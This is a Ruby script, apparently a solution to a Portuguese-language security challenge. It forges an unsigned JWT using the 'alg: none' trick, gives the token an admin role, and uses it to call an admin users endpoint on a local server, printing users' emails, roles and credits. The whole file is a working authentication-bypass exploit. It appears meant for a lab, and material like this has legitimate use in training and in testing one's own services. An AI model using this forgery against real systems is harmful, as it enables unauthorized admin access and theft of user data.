#!/usr/bin/env ruby
require 'base64'
require 'json'
require 'net/http'
require 'uri'

BASE = "http://localhost:3000"

puts "=" * 55
puts "DESAFIO 03 — JWT alg:none"
puts "=" * 55
puts ""

header  = { "alg" => "none", "typ" => "JWT" }

payload = {
  "sub"  => "42",
  "role" => "admin",
  "iat"  => Time.now.to_i,
  "exp"  => (Time.now + 3600).to_i
}

enc = ->(h) { Base64.urlsafe_encode64(h.to_json, padding: false) }

header_enc  = enc.(header)
payload_enc = enc.(payload)

forged_token = "#{header_enc}.#{payload_enc}."

puts "Header  : #{header.to_json}"
puts "Payload : #{payload.to_json}"
puts ""
puts "Token forjado:"
puts forged_token
puts ""

puts "Testando GET /api/admin/users com token forjado..."
puts ""

uri = URI("#{BASE}/api/admin/users")
req = Net::HTTP::Get.new(uri)
req["Authorization"] = "Bearer #{forged_token}"
req["Accept"]        = "application/json"

begin
  res = Net::HTTP.start(uri.hostname, uri.port) { |h| h.request(req) }
  puts "HTTP Status: #{res.code}"
  puts ""

  if res.code == "200"
    users = JSON.parse(res.body)
    puts "✓ SUCESSO — Lista de usuários retornada:"
    users.each do |u|
      puts "  ID #{u['id']}: #{u['email']} (#{u['role']}, #{u['credits']} créditos)"
    end
    puts ""
    puts "✓ DESAFIO 03 CONCLUÍDO — admin sem secret usando alg:none"
  else
    puts "✗ Resposta: #{res.body}"
  end
rescue => e
  puts "ERRO de conexão: #{e.message}"
  puts "Verifique se o servidor está rodando em #{BASE}"
end

puts "=" * 55
